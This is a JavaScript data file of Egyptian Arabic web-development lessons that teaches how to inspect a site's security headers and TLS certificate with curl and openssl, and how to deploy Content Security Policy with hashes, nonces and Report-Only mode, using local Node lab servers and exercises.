// تكملة تاب web: الأقسام دي بتتضاف للتاب اللي اتعرّف في js/tabs/web/01.js (شرح حقول الدرس في أوله)
MORE("web", [
    {
      t: "فحص الموقع من بره",
      l: 3,
      n: "اللي جوجل والمهاجمين والأدوات بيشوفوه. اعمل الفحص ده لمواقعك انت أو المواقع اللي عندك إذن تختبرها",
      projects: [
        { lvl: 'صغير', t: R`تقرير headers الأمان`, what: R`سكربت بياخد دومين ويطبع الـ security headers (HSTS و CSP و X-Frame-Options و nosniff و Referrer-Policy) وتاريخ انتهاء الشهادة، ويدّي درجة بسيطة. من دروس «Security headers و SSL» و «Content Security Policy».`, done: R`على موقعين بيطلّع جدولين ودرجتين، والشهادة اللي فاضلها أقل من ١٤ يوم بتتعلّم أحمر، والدومين الغلط بيطلّع رسالة مش crash.` },
        { lvl: 'صغير', t: R`فاحص SEO لصفحة`, what: R`سكربت بيطبع title وطوله، و description، و og:image وهل بترجع [[200]]، و canonical، و noindex، و robots.txt و sitemap. من درس «SEO من الترمنال».`, done: R`على ٣ صفحات بيطلع جدول، وصفحة فيها [[noindex]] متعلّمة، و og:image مكسورة بتتكتب [[404]].` },
        { lvl: 'متوسط', t: R`CSP من Report-Only لـ enforce`, what: R`على موقع عندك: حط CSP Report-Only، واعمل endpoint يجمّع التقارير، وصلّح كل مخالفة (انقل inline لملفات، hash أو nonce للباقي)، وبعد أسبوع حوّلها enforce. من درس «Content Security Policy».`, done: R`ملخص التقارير قبل وبعد (عدد المخالفات لكل directive)، وصفر مخالفات قبل التحويل، و Console نضيف على كل الصفحات بعد enforce.` },
        { lvl: 'متوسط', t: R`مراقب «التعديل وصل؟»`, what: R`سكربت بعد كل نشر بيستنى الموقع يرد، ويتأكد إن نص أو hash ملف معيّن اتغيّر فعلًا (مش كاش)، وإن مفيش [[http://]] ولا CSP errors جديدة في الصفحة الرئيسية. من دروس «التعديل وصل؟ curl و grep» و «Mixed content و HTTPS».`, done: R`بعد نشر حقيقي بيقول «وصل» ومعاه الوقت، ولو الـ CDN لسه بيرجّع القديم بيستنى ويعيد لحد حد أقصى ويقول «لسه قديم»، و exit code صح.` },
        { lvl: 'كبير', t: R`أداة «تشخيص موقع» كاملة`, what: R`نسخة متينة من [[check.mjs]] بتاع «مشروع تشخيص موقع بطيء ومكسور» لأي موقع: لستة صفحات من sitemap، والفحوصات الـ ٧ لكل صفحة على مقاسين، و ٣ قياسات والوسط، و lint للـ HTML المنزّل، وتقرير HTML وملف JSON، و exit code للـ CI، ولوج، و timeout لكل صفحة.`, done: R`على المعمل المكسور بتطلّع الـ ٨ مشاكل، وعلى المتصلّح صفر، وعلى موقع ٢٠ صفحة بتخلص في أقل من ٥ دقايق، وصفحة بتقع مبتوقفش الباقي، وتشغيلها مرتين بيطلّع نفس النتيجة.`, ext: R`زوّد فحص headers الأمان و SEO لكل صفحة، وصفحة تاريخ بتوري الأرقام بتتحسن ولا بتسوء من نشر لنشر.` },
        { lvl: 'فكرة', t: R`خدمة «فحص موقعك في ٥ دقايق»`, what: R`صفحة بيحط فيها حد رابط موقعه (مع موافقة إنه بتاعه)، وتشغّل فحوصات التاب كله (أداء، وأمان، و SEO، و mixed content، و layout على الموبايل) وتطلّع تقرير بلغة بسيطة لصاحب محل مش مبرمج. انت بتحدد الفحوصات والشكل.`, done: R`٣ مواقع حقيقية (بإذن أصحابها) اتفحصت، والتقرير مفهوم لحد مش تقني (سألته)، وفيه rate limit عشان الخدمة متتستخدمش لفحص مواقع الناس من غير إذن.`, ext: R`زوّد إعادة فحص شهرية وإيميل بالتغيير، وخليها مصدر دخل صغير (فحص مجاني وتقرير مفصّل بفلوس).` },
      ],
      items: [
        {
          cmd: "Security headers و SSL",
          title: "الحماية الأساسية",
          desc: "[[Strict-Transport-Security]] بيجبر HTTPS، و [[Content-Security-Policy]] بيحدد السكربتات المسموحة، و [[X-Frame-Options]] بيمنع الموقع يتحط جوه iframe. أول أمر بيطبع اللي موجود منهم. ولتقرير كامل: securityheaders.com بيدّي درجة للـ headers، و ssllabs.com/ssltest بيفحص الشهادة وإعدادات الـ SSL.",
          example: R`curl -sI https://example.com | grep -iE "strict-transport|content-security|x-frame|x-content-type|referrer-policy"`,
          try: "افحص موقعك على securityheaders.com، وضيف ناقص واحد في Nginx بـ [[add_header]].",
          flag: "term",
          deep: {
            why: "موقعك محتاج يبعت headers معينة تقول للمتصفح «فعّل الحماية». بدونها حتى لو الكود تمام، المتصفح مش هيفعّل بعض الحمايات.",
            how: R`Security headers هي response headers بيبعتها السيرفر:

[[Strict-Transport-Security]] (HSTS) بيقول للمتصفح «استخدم HTTPS دايمًا»، يمنع SSL stripping.

[[Content-Security-Policy]] بيحدد من أين يُسمح بتحميل scripts. أقوى حماية ضد XSS.

[[X-Frame-Options: DENY]] بيمنع الموقع يتحط جوه iframe على موقع تاني (clickjacking).

[[X-Content-Type-Options: nosniff]] بيمنع المتصفح يخمّن نوع الملف.

securityheaders.com بيدّيك درجة. مع Nginx بتضيفها بـ [[add_header]].`,
            when: "بعد ما ترفع موقع: افحصه على securityheaders.com. واستهدف درجة A.",
            mistakes: "CSP بياخد وقت عشان تضبطه. ابدأ بـ report-only mode يجمعلك violations من غير ما يمنع حاجة."
          },
          teach: R`## الأول: الـ headers دي تعليمات حماية للمتصفح

السيرفر بيبعتها مع الرد، والمتصفح بيشغّل حمايات معينة لما يشوفها. لو مش موجودة، الحماية مش شغالة. المثال بيشوف أنهي موجود. اتشغّل في [[docker run --rm ubuntu:24.04]] على [[example.com]] و [[api.github.com]]، وعلى سيرفر محلي.

---

## ١. الأمر

~~~bash
curl -sI https://example.com | grep -iE "strict-transport|content-security|x-frame|x-content-type|referrer-policy"
~~~

- [[curl -sI]]: الـ headers بس من غير شريط تحميل.
- [[| grep -iE "a|b|c"]]: سيب السطور اللي فيها أي واحدة من الكلمات، من غير فرق capital و small.

~~~text الناتج على example.com
(ولا سطر)
exit=1
~~~

[[grep]] مطلعش حاجة وخرج بـ exit code [[1]] (يعني «ملقتش»). example.com مش باعت ولا header أمان من الخمسة. نفس الأمر على api.github.com:

~~~text الناتج على api.github.com
Strict-Transport-Security: max-age=31536000; includeSubdomains; preload
X-Frame-Options: deny
X-Content-Type-Options: nosniff
Referrer-Policy: origin-when-cross-origin, strict-origin-when-cross-origin
Content-Security-Policy: default-src 'none'
~~~

---

## ٢. كل header بيعمل إيه

| الـ header | القيمة في github | معناها |
|---|---|---|
| [[Strict-Transport-Security]] (HSTS) | [[max-age=31536000; includeSubdomains; preload]] | سنة كاملة متفتحش الموقع ده غير بـ HTTPS، وكل الـ subdomains كمان |
| [[X-Frame-Options]] | [[deny]] | ممنوع أي موقع يحطني جوه iframe (ضد clickjacking) |
| [[X-Content-Type-Options]] | [[nosniff]] | صدّق الـ Content-Type، متخمّنش نوع الملف |
| [[Referrer-Policy]] | [[strict-origin-when-cross-origin]] (آخر قيمة بتكسب) | لمواقع تانية ابعت الدومين بس من غير المسار |
| [[Content-Security-Policy]] | [[default-src 'none']] | مسموح تحمّل إيه ومنين. [['none']] = ولا حاجة (ده API مش صفحة، فمحتاجش يحمّل حاجة) |

## ٣. على سيرفرك

أضفت ٤ منهم في Express وجربت نفس الفكرة بـ PowerShell:

~~~text curl.exe -sI http://127.0.0.1:8791/secure | Select-String ...
Strict-Transport-Security: max-age=31536000; includeSubDomains
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
Referrer-Policy: strict-origin-when-cross-origin
~~~

وفي Nginx (من الـ docs، مش متجرّب هنا) كل واحد سطر [[add_header]] في الـ [[server]] block، و [[always]] في الآخر عشان يتبعت حتى مع ردود الـ errors.

## الخلاصة

- [[curl -sI | grep]] بيوريك الموجود، واللي مش ظاهر ناقص.
- ابدأ بـ [[X-Content-Type-Options: nosniff]] و [[X-Frame-Options]] و HSTS. و CSP آخر حاجة وبـ Report-Only الأول.
- securityheaders.com يدّيك درجة، و ssllabs.com/ssltest للشهادة.`,
          lines: ["الـ headers بس، وفلتر على headers الأمان الخمسة. اللي مش ظاهر يبقى ناقص."],
          sol: R`securityheaders.com هيديك درجة من F لـ A+ وقايمة Missing Headers. موقع Nginx جديد من غير إعدادات غالبًا بياخد F أو D. أسهل واحد تضيفه وتقفل بيه ثغرة حقيقية:

[[add_header X-Content-Type-Options "nosniff" always;]]

حطه في الـ [[server]] block، واعمل [[sudo nginx -t]] (المفروض [[syntax is ok]] و [[test is successful]]) وبعدين [[sudo systemctl reload nginx]]، وشغّل أمر الـ curl تاني: السطر هيظهر.

لو ما ظهرش: فيه [[add_header]] تاني جوه [[location]] (ولما location فيها add_header بتلغي كل اللي ورثته من server)، أو الرد error ونسيت [[always]]. سيب CSP للآخر وابدأها بـ [[Content-Security-Policy-Report-Only]] لأنها بتكسر سكربتات. (مقدرتش أجرّب Nginx حقيقي هنا.)`,
          practice: [
            { lvl: 'سريع', t: R`**مراجعة:** شغّل سطر الدرس على موقعك واكتب جدول: الـ header، وموجود ولا لأ، وبيحمي من إيه في نص سطر.`, done: R`الجدول فيه الـ ٥ headers، والناقص متعلّم عليه ومعاه المهاجم اللي بيستغله (clickjacking، أو sniffing، أو downgrade لـ http).`, sol: R`~~~bash
curl -sI http://127.0.0.1:8970/partial | grep -iE "strict-transport|content-security|x-frame|x-content-type|referrer-policy"
~~~

| الـ header | موجود؟ | بيحمي من إيه |
|---|---|---|
| [[Strict-Transport-Security]] | ناقص | downgrade لـ http: المتصفح يرفض غير https |
| [[Content-Security-Policy]] | ناقص | XSS: سكربتات من مصادر مش مسموحة |
| [[X-Frame-Options]] | ناقص | clickjacking: صفحتك جوه iframe بتاع مهاجم |
| [[X-Content-Type-Options]] | موجود | sniffing: تخمين نوع الملف |
| [[Referrer-Policy]] | موجود | تسريب الرابط الكامل لمواقع تانية |

[[grep -iE]] من غير حساسية حروف، لأن HTTP/2 بيكتب الأسامي small. والسطر بيقرا headers **الصفحة**، فلو الموقع بيحطها على HTML بس، هتحتاج تجرّب ملف كمان.

الغلطة: تعتبر [[grep]] الفاضي عطل. ده معناه إن الـ 5 ناقصين، زي [[example.com]] في الدرس، و exit [[1]]. ووجود [[Content-Security-Policy]] مش معناه إنه قوي، فاقراه.

~~~text الناتج (الصفحة ناقصة ٣)
X-Content-Type-Options: nosniff
Referrer-Policy: strict-origin-when-cross-origin
~~~` },
            { lvl: 'تطبيق', t: R`**ابني:** سيرفر Node (أو بلوك nginx) بيحط الـ ٥ headers لكل رد، وبعدين اختبر بسطر الدرس، وجرّب تحط الصفحة جوه [[<iframe>]] من صفحة على بورت تاني.`, done: R`السطر بيطبع الـ ٥، والـ iframe فاضي وفي Console رسالة إن الصفحة رفضت تتعرض في frame ([[X-Frame-Options]] أو [[frame-ancestors]]).`, sol: R`~~~js secure.mjs
import http from "node:http";
const sec = {
  "Strict-Transport-Security": "max-age=300; includeSubDomains",
  "Content-Security-Policy": "default-src 'self'; frame-ancestors 'none'",
  "X-Frame-Options": "DENY",
  "X-Content-Type-Options": "nosniff",
  "Referrer-Policy": "strict-origin-when-cross-origin",
};
http.createServer((req, res) => {
  res.writeHead(200, { "Content-Type": "text/html; charset=utf-8", ...sec });
  res.end("<!doctype html><h1>محمي</h1>");
}).listen(8970, "127.0.0.1");
http.createServer((req, res) => {
  res.writeHead(200, { "Content-Type": "text/html" });
  res.end('<!doctype html><iframe src="http://127.0.0.1:8970/"></iframe>');
}).listen(8971, "127.0.0.1");
~~~
~~~bash
curl -sI http://127.0.0.1:8970/ | grep -iE "strict-transport|content-security|x-frame|x-content-type|referrer-policy"
~~~

افتح [[http://127.0.0.1:8971/]]: الـ iframe فاضي.

بورت تاني معناه origin تاني، فالـ [[frame-ancestors 'none']] رفض. و [[X-Frame-Options]] نفس الفكرة للمتصفحات القديمة، و [[frame-ancestors]] الأحدث وهو اللي بيكسب، وعشان كده الرسالة منه.

و [[Strict-Transport-Security]] على http بيتجاهله المتصفح، لازم https. و [[max-age=300]] عشان بتجرّب، زي التمرين الأخير.

الغلطة: تحط [[X-Frame-Options: DENY]] وموقعك نفسه بيعرض صفحة منه في iframe. استخدم [[SAMEORIGIN]] أو [[frame-ancestors 'self']].

~~~text الناتج
Strict-Transport-Security: max-age=300; includeSubDomains
Content-Security-Policy: default-src 'self'; frame-ancestors 'none'
X-Frame-Options: DENY
X-Content-Type-Options: nosniff
Referrer-Policy: strict-origin-when-cross-origin

Console على 8971:
Framing 'http://127.0.0.1:8970/' violates the following Content Security Policy directive: "frame-ancestors 'none'". The request has been blocked.
~~~` },
            { lvl: 'تطبيق', t: R`**الشهادة:** [[openssl s_client -connect example.com:443 -servername example.com </dev/null 2>/dev/null | openssl x509 -noout -dates -issuer -ext subjectAltName]] على موقعك.`, done: R`عندك تاريخ الانتهاء، والجهة اللي أصدرت، والأسماء اللي في الشهادة، وكاتب كام يوم فاضل.`, sol: R`~~~bash
openssl s_client -connect 127.0.0.1:8972 -servername shop.test </dev/null 2>/dev/null | openssl x509 -noout -dates -issuer -ext subjectAltName

end=$(openssl s_client -connect 127.0.0.1:8972 -servername shop.test </dev/null 2>/dev/null | openssl x509 -noout -enddate | cut -d= -f2)
echo $(( ( $(date -d "$end" +%s) - $(date +%s) ) / 86400 )) days left
~~~

- [[s_client]]: بيعمل اتصال TLS ويطبع الشهادة.
- [[-servername]]: الاسم في TLS (SNI). على سيرفر فيه أكتر من موقع، من غيره هتاخد شهادة موقع تاني.
- [[</dev/null]]: يقفل الدخل، فالأمر ميفضلش مستني.
- [[2>/dev/null]]: يخفي تفاصيل الاتصال.
- [[openssl x509]]: بيقرا الشهادة من الدخل، و [[-dates]] التواريخ، و [[-issuer]] الجهة، و [[-ext subjectAltName]] الأسامي.

الأسامي في [[subjectAltName]] هي المهمة، و [[CN]] لوحده مبيتقراش في المتصفحات الحديثة.

الغلطة: تنسى [[-servername]] وتقلق من شهادة غلط. أو تحسب الأيام على ماك بنفس [[date -d]]، لأن BSD بيستخدم [[-j -f]].

المعمل شهادة محلية بـ 30 يوم، فـ issuer هو نفسه (self-signed). على موقعك هتلاقي جهة زي Let's Encrypt:

~~~text الناتج
notBefore=Nov  4 08:08:25 2026 GMT
notAfter=Dec  4 08:08:25 2026 GMT
issuer=CN=shop.test
X509v3 Subject Alternative Name:
    DNS:shop.test, DNS:*.shop.test, DNS:evil.test, DNS:localhost, IP Address:127.0.0.1
29 days left
~~~` },
            { lvl: 'تحدي', t: R`**اشرحها:** ليه [[Strict-Transport-Security: max-age=31536000; includeSubDomains]] ممكن يكسر subdomain لسه على http؟ وليه تبدأ بـ [[max-age]] صغير؟ ٤ سطور.`, done: R`كاتب إن المتصفح بيفتكر القاعدة سنة ومبيقبلش http لأي subdomain، فأي subdomain مالوش شهادة بيقع، ومفيش زرار «تخطّي» للمستخدم، فتبدأ بـ ٣٠٠ ثانية وتكبّر.`, sol: R`~~~text إجابة نموذجية
المتصفح بيحفظ القاعدة لمدة max-age (سنة هنا)، وبعدها بيرفض http لكل subdomain، من غير ما يسأل السيرفر.
فأي subdomain لسه على http أو مالوش شهادة بيقع، ومفيش زرار «تخطّي» للمستخدم.
ومش هتقدر ترجّع القاعدة بسرعة، لأنها محفوظة في متصفح كل زائر لحد ما تنتهي.
فتبدأ بـ max-age=300، وتتأكد إن كل subdomain شغال، وتكبّر تدريجي.
~~~

[[includeSubDomains]] معناها الموقع وكل اللي تحته، فـ [[legacy.shop.example]] القديم هيقع، حتى لو ماحدش فاكره.

الغلطة: تحط سنة من أول يوم. ده زي باب بيتقفل ومفتاحه عند كل زائر. والـ [[preload]] أخطر، لأنه بيتكتب في المتصفح نفسه.

ده من وثائق MDN، ومفيش معمل https حقيقي بشهادة موثوقة هنا، لأن المتصفح بيتجاهل الـ header مع أخطاء الشهادة:

~~~text الناتج
٤ سطور: الحفظ لمدة max-age، و subdomain من غير شهادة يقع، ومفيش تخطّي، وتبدأ بـ 300.
~~~` },
          ],
        },
        {
          cmd: "Content Security Policy",
          title: "CSP: السكربت مش شغال والرسالة بتقول violates the following Content Security Policy directive: تقراها، وتسمح بـ hash أو nonce، وتجرّب بـ Report-Only",
          desc: R`**Content-Security-Policy** (CSP) header بيقول للمتصفح «السكربتات والصور والـ fetch مسموحة من فين بس». لو حصل XSS وحد حقن [[<script>]] في صفحتك، الـ CSP بيمنعه يشتغل. والتمن: أي سكربت inline (حتى بتاعك)، وأي [[onclick=""]]، وأي [[eval]]، بيتمنعوا لحد ما تسمح بيهم. ولما ده يحصل Console بيكتب سطر أحمر فيه **السبب والحل**: [[Executing inline script violates the following Content Security Policy directive 'script-src 'self''. Either the 'unsafe-inline' keyword, a hash ('sha256-...'), or a nonce ('nonce-...') is required...]]. الـ hash اللي في الرسالة هو بالظبط اللي تحطه في الـ header عشان السكربت ده بالذات يشتغل.

٣ طرق تسمح: **انقل الكود لملف** ([[script-src 'self']] بيسمح بيه)، أو **hash** للسكربت الـ inline ([[openssl dgst -sha256 -binary | openssl base64]] بيطلّع نفس الرقم)، أو **nonce** عشوائي جديد مع كل رد على السيرفر و [[nonce="..."]] على كل [[<script>]]. وقبل ما تقفل على موقع شغّال: [[Content-Security-Policy-Report-Only]] بيكتب المخالفات في Console ويبعتها لـ [[report-uri]] **من غير ما يمنع** حاجة. وفخ اتقاس: CSP بـ [[nonce]] لوحده بيمنع كمان ملفات [[<script src>]] اللي من غير nonce حتى لو من نفس الموقع.`,
          example: R`Content-Security-Policy: script-src 'self'
Content-Security-Policy: script-src 'self' 'sha256-zGiH9C4oJq+7evMPu/gfItAWocUyL9EP8dsJ7tDCutM='
Content-Security-Policy: script-src 'nonce-r4nd0m'
Content-Security-Policy-Report-Only: script-src 'self'; report-uri /csp-report
echo -n "document.body.dataset.boot='ok'" | openssl dgst -sha256 -binary | openssl base64
document.addEventListener("securitypolicyviolation", e => console.log(e.violatedDirective, e.blockedURI, e.disposition))
curl -sI https://example.com | grep -i "^content-security-policy"`,
          lines: [
            R`أبسط سياسة مفيدة: السكربتات من نفس الموقع بس ([[self]] = نفس الـ scheme والدومين والبورت). أي [[<script>]] inline، أو [[onclick]] في الـ HTML، أو [[eval]]، أو سكربت من دومين تاني، بيتمنع. باقي الأنواع (صور، CSS، fetch) مفيش عليها قيود لأن مفيش [[default-src]].`,
            R`نفس الكلام ومعاه سكربت inline واحد بعينه مسموح: [[sha256-...]] هو hash لنص السكربت **بالظبط** (من بعد [[<script>]] لحد [[</script>]]، بالمسافات). لو غيّرت حرف في السكربت، الـ hash يتغيّر ويتمنع تاني. الرقم ده Chrome كتبه بنفسه في رسالة المنع.`,
            R`nonce: السيرفر بيولّد قيمة عشوائية مع **كل رد** ويحطها في الـ header وفي [[<script nonce="r4nd0m">]]. المهاجم مش عارف القيمة فسكربته المحقون مش هيشتغل. وخد بالك: هنا مفيش [[self]]، فـ [[<script src="/app.js">]] من غير nonce اتمنع هو كمان (اتجرّب). [[r4nd0m]] هنا للمعمل بس: في الحقيقة قيمة جديدة عشوائية كل مرة.`,
            R`Report-Only: نفس السياسة، بس المتصفح **مبيمنعش**: بيكتب في Console [[The policy is report-only, so the violation has been logged but no further action has been taken.]] وبيبعت POST بـ JSON ([[application/csp-report]]) لـ [[report-uri]]. كده تعرف إيه اللي هيتكسر قبل ما تقفل.`,
            R`احسب الـ hash بنفسك: [[echo -n]] من غير سطر جديد في الآخر (لأن السطر الجديد جزء من النص)، و [[openssl dgst -sha256 -binary]] الـ hash كـ bytes، و [[openssl base64]] يحوّلها. الناتج هنا [[zGiH9C4oJq+7evMPu/gfItAWocUyL9EP8dsJ7tDCutM=]]، نفس اللي Chrome كتبه.`,
            R`من جوه الصفحة: event [[securitypolicyviolation]] بيتنادى مع كل مخالفة، وفيه [[violatedDirective]] (زي [[script-src-elem]] أو [[script-src-attr]] أو [[img-src]])، و [[blockedURI]] ([[inline]] أو [[eval]] أو الرابط)، و [[disposition]] ([[enforce]] = اتمنع، [[report]] = Report-Only). ممكن تبعته لسيرفرك.`,
            R`من بره: موقعك بيرجّع CSP أصلًا؟ وإيه هي؟ [[grep -i]] بيمسك الاتنين (العادي و [[-report-only]]) لأنهم بيبدأوا بنفس الكلمة، و [[^]] عشان يمسك اسم الـ header في أول السطر بس مش كلمة جوه header تاني.`,
          ],
          try: R`اعمل سيرفر Node بيرجّع نفس الصفحة (سكربت inline، و [[<script src="/app.js">]]، و زرار [[onclick]]، و [[eval]]، وصورة من دومين تاني) بـ ٥ سياسات: [[script-src 'self']]، وبعدها مع الـ hash اللي Chrome طبعه، و nonce بس، و Report-Only بـ [[report-uri]]، و [[default-src 'self'; img-src 'self']]. لكل واحدة اقرا Console، وشوف أنهي حاجة اشتغلت، وفي Report-Only اطبع اللي وصل لـ [[/csp-report]].`,
          deep: {
            why: R`XSS (سكربت محقون في صفحتك من تعليق أو اسم يوزر أو parameter) بيقدر يعمل أي حاجة اليوزر يقدر يعملها: يسرق التوكن من localStorage، يبعت طلبات، يغيّر الصفحة. تصليح كل مكان بيطبع بيانات صح هو الحل الأول، و CSP هو الشبكة التانية: حتى لو فيه ثغرة نسيتها، السكربت المحقون مش هيشتغل لأنه inline أو من دومين مش مسموح.`,
            how: R`المتصفح بيقرا الـ header مع الصفحة، ولكل حاجة الصفحة عايزة تحمّلها أو تشغّلها بيشوف الـ directive المناسب: [[script-src-elem]] لـ [[<script>]]، و [[script-src-attr]] لـ [[onclick]] وأخواتها، و [[img-src]] و [[connect-src]] (fetch و WebSocket) و [[style-src]] و [[font-src]] و [[frame-src]]... لو الـ directive مش مكتوب بيرجع لـ [[script-src]] وبعدين [[default-src]] (Chrome بيقول ده في الرسالة: [[Note that 'script-src-elem' was not explicitly set, so 'script-src' is used as a fallback.]]). سكربت inline بيعدّي لو فيه [[unsafe-inline]] (وده بيلغي الحماية)، أو hash بتاع نصه موجود، أو nonce بتاعه مطابق. الـ hashes مبتنطبقش على [[onclick]] إلا مع [[unsafe-hashes]] (Chrome كاتب ده في الرسالة). وأي مخالفة: سطر في Console، و event [[securitypolicyviolation]]، و report لـ [[report-uri]] أو [[report-to]] لو موجودين. و Report-Only نفس الحسابات بالظبط بس من غير منع، وتقدر تبعت الاتنين مع بعض (سياسة شغالة، وسياسة أشد بتتجرّب).`,
            when: R`أي موقع فيه login أو بيانات يوزرز. ابدأ بـ Report-Only على الإنتاج أسبوع، واقرا التقارير، وصلّح (انقل الـ inline لملفات، وشيل [[onclick]] واستخدم [[addEventListener]])، وبعدين حوّلها لـ enforce. ولو الـ framework بيعمل سكربتات inline (Next.js بيعمل)، nonce من الـ middleware هو الطريق: درس «CSP nonce» في تاب Next.js. و [[frame-ancestors]] (مين يقدر يحطك في iframe) جزء من CSP وبديل [[X-Frame-Options]] (درس «Security headers و SSL»).`,
            mistakes: R`تحط [[unsafe-inline]] عشان «كله يشتغل» (السكربت المحقون inline برضه، فالحماية راحت). تستخدم nonce ثابت في كل الردود (المهاجم يشوفه ويستخدمه). تنسى إن nonce لوحده بيمنع ملفاتك من غير nonce. تحسب الـ hash بـ [[echo]] من غير [[-n]] (السطر الجديد بيغيّر الـ hash). تحط CSP في [[<meta>]] وتفتكر [[frame-ancestors]] و [[report-uri]] شغالين (مبيشتغلوش في meta، من MDN). تكتب [[default-src 'self']] فجأة على موقع شغّال فالصور والخطوط والـ analytics من بره يقعوا كلهم مرة واحدة (في المعمل: [[Loading the image ... violates ... "img-src 'self'"]]). أو تقفل وتمشي من غير ما تفتح Console على كل الصفحات.`
          },
          teach: R`## الأول: CSP بيمنع إيه

اتجرّب كله في Chrome 156 (headless) على سيرفر Node 24 محلي، والرسايل من DevTools Protocol بالنص (نفس اللي Console بيعرضه).

الصفحة فيها ٥ حاجات، وكل سياسة بنشوف أنهي فيهم اشتغل:

~~~html الصفحة
<script>document.body.dataset.boot='ok'</script>
<script src="/app.js"></script>                     <!-- بيكتب dataset.file -->
<button onclick="this.dataset.c=1">x</button>
<img src="https://cdn.test/logo.png">
<script>try { eval('1+1') } catch (e) { console.log('eval:', e.message) }</script>
~~~

وعلشان نشوف المخالفات من جوه الصفحة كمان:

~~~javascript
document.addEventListener("securitypolicyviolation", e =>
  console.log("VIOLATION", e.violatedDirective, e.blockedURI, e.disposition));
~~~

---

## ١. [[script-src 'self']]

~~~text اللي اشتغل
{"file":"ok","clicked":"no"}
~~~

[[app.js]] (ملف من نفس الموقع) اشتغل. السكربت الـ inline لأ ([[boot]] مش موجود)، والزرار لأ. والرسايل:

~~~text Console
Executing inline script violates the following Content Security Policy directive 'script-src 'self''. Either the 'unsafe-inline' keyword, a hash ('sha256-zGiH9C4oJq+7evMPu/gfItAWocUyL9EP8dsJ7tDCutM='), or a nonce ('nonce-...') is required to enable inline execution. The action has been blocked.
Executing inline event handler violates the following Content Security Policy directive 'script-src 'self''. Either the 'unsafe-inline' keyword, a hash ('sha256-...'), or a nonce ('nonce-...') is required to enable inline execution. Note that hashes do not apply to event handlers, style attributes and javascript: navigations unless the 'unsafe-hashes' keyword is present. The action has been blocked.
~~~

اقرا الرسالة كده:

| الحتة | معناها |
|---|---|
| [[Executing inline script]] | إيه اللي اتمنع (سكربت جوه الـ HTML) |
| [['script-src 'self'']] | أنهي directive اتخالف، وقيمته |
| [[a hash ('sha256-zGiH...')]] | الـ hash بتاع السكربت ده بالظبط: انسخه |
| [[inline event handler]] | [[onclick]] وأخواتها: الـ hash مش هينفع هنا (إلا بـ [[unsafe-hashes]]) |
| [[The action has been blocked.]] | اتمنع فعلًا (مش Report-Only) |

كل سكربت inline ليه سطر لوحده وليه hash مختلف (الصفحة فيها ٣، فـ ٣ رسايل بـ ٣ hashes).

---

## ٢. سمحت بسكربت واحد بالـ hash

نسخت الـ hash من الرسالة للـ header: [[script-src 'self' 'sha256-zGiH9C4oJq+7evMPu/gfItAWocUyL9EP8dsJ7tDCutM=']]

~~~text اللي اشتغل
{"boot":"ok","file":"ok","clicked":"no"}
~~~

[[boot]] اشتغل، والاتنين التانيين (بـ hashes تانية) لسه ممنوعين، والزرار لسه ممنوع. ونفس الرقم من الترمنال:

~~~text echo -n "document.body.dataset.boot='ok'" | openssl dgst -sha256 -binary | openssl base64
zGiH9C4oJq+7evMPu/gfItAWocUyL9EP8dsJ7tDCutM=
~~~

(وبـ Node: [[crypto.createHash("sha256").update(text).digest("base64")]]، نفس الناتج.)

---

## ٣. nonce بس: فخ

[[script-src 'nonce-r4nd0m']]، والسكربتات الـ inline عليها [[nonce="r4nd0m"]]:

~~~text اللي اشتغل
{"boot":"ok","clicked":"no"}
~~~

~~~text Console
Loading the script 'http://127.0.0.1:8098/app.js' violates the following Content Security Policy directive: "script-src 'nonce-r4nd0m'". Note that 'script-src-elem' was not explicitly set, so 'script-src' is used as a fallback. The action has been blocked.
eval: Evaluating a string as JavaScript violates the following Content Security Policy directive because 'unsafe-eval' is not an allowed source of script: script-src 'nonce-r4nd0m'".
VIOLATION script-src-elem http://127.0.0.1:8098/app.js enforce
VIOLATION script-src-attr inline enforce
VIOLATION script-src eval enforce
~~~

الـ inline اللي عليه nonce اشتغل، بس **[[app.js]] اتمنع** رغم إنه من نفس الموقع: مفيش [[self]] في السياسة، ومفيش nonce على الـ tag بتاعه. يا إما [[nonce]] على كل [[<script src>]] كمان، يا إما [[script-src 'self' 'nonce-...']]. و [[eval]] اتمنع لأن مفيش [[unsafe-eval]] (ورسالته بتيجي كـ exception جوه الكود، مش سطر لوحده).

والـ nonce لازم يتولّد **جديد مع كل رد** (16 bytes عشوائية base64 مثلًا: [[crypto.randomBytes(16).toString("base64")]]). nonce ثابت = مفيش حماية.

---

## ٤. Report-Only: جرّب من غير ما تكسر

[[Content-Security-Policy-Report-Only: script-src 'self'; report-uri /csp-report]]

~~~text اللي اشتغل
{"boot":"ok","file":"ok","clicked":"1"}
~~~

**كله اشتغل** (حتى الزرار)، والرسايل بقت info بدل error:

~~~text Console
Executing inline script violates the following Content Security Policy directive 'script-src 'self''. ... The policy is report-only, so the violation has been logged but no further action has been taken.
~~~

وده اللي وصل السيرفر على [[/csp-report]] (واحد من ٦):

~~~json POST /csp-report (content-type: application/csp-report)
{"csp-report":{"document-uri":"http://127.0.0.1:8098/ro","referrer":"","violated-directive":"script-src-elem","effective-directive":"script-src-elem","original-policy":"script-src 'self'; report-uri /csp-report","disposition":"report","blocked-uri":"inline","line-number":1,"column-number":15,"source-file":"http://127.0.0.1:8098/ro","status-code":200,"script-sample":""}}
~~~

[[line-number]] و [[column-number]] بيقولوك مكان السكربت في الصفحة، فتعرف تصلّح إيه. سيب Report-Only على الإنتاج أسبوع، واجمع التقارير، وصلّح، وبعدين حوّلها [[Content-Security-Policy]].

---

## ٥. [[default-src 'self']]: بيقفل كل حاجة

~~~text Console (من ضمن الرسايل)
Executing inline script violates the following Content Security Policy directive 'default-src 'self''. ... Note also that 'script-src' was not explicitly set, so 'default-src' is used as a fallback. The action has been blocked.
Loading the image 'https://cdn.test/logo.png' violates the following Content Security Policy directive: "img-src 'self'". The action has been blocked.
~~~

[[default-src]] هو الاحتياطي لكل الأنواع. سياسة كاملة لموقع عادي شكلها كده (عدّل الدومينات):

~~~text
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-...'; img-src 'self' https://cdn.shop.example data:; connect-src 'self' https://api.shop.example; font-src 'self'; frame-ancestors 'none'; base-uri 'self'; form-action 'self'
~~~

---

## ٦. تشوفه فين في DevTools

- **Console:** السطور الحمرا (أو info في Report-Only) بالنص اللي فوق.
- **Network ثم الصفحة نفسها ثم Headers:** الـ CSP في Response Headers. والطلب اللي اتمنع (صورة أو سكربت) بيبان أحمر وسببه [[csp]].
- **Issues** (Command Menu ثم Show Issues): بيجمّع مخالفات CSP بالعنصر والسطر.
